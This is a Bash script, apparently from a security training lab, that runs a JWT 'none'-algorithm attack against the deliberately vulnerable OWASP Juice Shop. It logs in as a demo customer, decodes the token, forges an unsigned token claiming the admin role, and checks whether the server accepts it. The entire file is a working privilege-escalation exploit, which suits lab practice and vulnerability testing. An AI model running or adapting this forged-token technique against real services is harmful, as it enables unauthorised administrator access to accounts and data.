#!/usr/bin/env bash
# JWT None-Algorithm Attack — OWASP A07
# docker exec -it lab-kali bash -c "bash /opt/scripts/jwt-attack.sh"
TARGET="${TARGET_URL:-http://juiceshop:3000}"
OUT="/opt/deliverables/jwt-attack"; mkdir -p "$OUT"
echo "═══ JWT None-Algorithm Attack ═══"

echo "[1/4] Login legítimo..."
LOGIN=$(curl -s -X POST "$TARGET/rest/user/login" -H "Content-Type: application/json" \
  -d '{"email":"customer@juice-sh.op","password":"customer"}')
JWT=$(echo "$LOGIN" | python3 -c "import sys,json; print(json.load(sys.stdin).get('authentication',{}).get('token','ERRO'))" 2>/dev/null)
[[ "$JWT" == "ERRO" ]] && { echo "Login falhou. Verifique se o Juice Shop está rodando."; exit 1; }
echo "  Token: ${JWT:0:40}..."

echo "[2/4] Decodificando payload..."
PAYLOAD=$(echo "$JWT" | cut -d. -f2 | python3 -c "
import sys, base64, json
s = sys.stdin.read().strip() + '=='
print(json.dumps(json.loads(base64.urlsafe_b64decode(s).decode()), indent=2))")
echo "$PAYLOAD"
echo "$PAYLOAD" > "$OUT/jwt-original.json"

echo "[3/4] Forjando token alg=none com role=admin..."
FORGED=$(python3 - "$PAYLOAD" << 'PYEOF'
import sys, base64, json
payload = json.loads(sys.argv[1])
payload['email'] = 'admin@juice-sh.op'
payload['role']  = 'admin'
payload['id']    = 1
h = base64.urlsafe_b64encode(b'{"alg":"none","typ":"JWT"}').rstrip(b'=').decode()
p = base64.urlsafe_b64encode(json.dumps(payload, separators=(',',':')).encode()).rstrip(b'=').decode()
print(f"{h}.{p}.")
PYEOF
)
echo "  Forjado: ${FORGED:0:60}..."
echo "$FORGED" > "$OUT/jwt-forged.txt"

echo "[4/4] Testando token forjado..."
RESP=$(curl -s "$TARGET/rest/user/whoami" -H "Authorization: Bearer $FORGED")
echo "$RESP" | python3 -m json.tool 2>/dev/null
echo "$RESP" > "$OUT/result.json"
EMAIL=$(echo "$RESP" | python3 -c "import sys,json; print(json.load(sys.stdin).get('data',{}).get('email','N/A'))" 2>/dev/null)
[[ "$EMAIL" == "admin@juice-sh.op" ]] && echo "  ✅ VULNERÁVEL — token forjado aceito como admin!" || echo "  🛡 MITIGADO"
echo "═══ Resultados em: $OUT/ ═══"
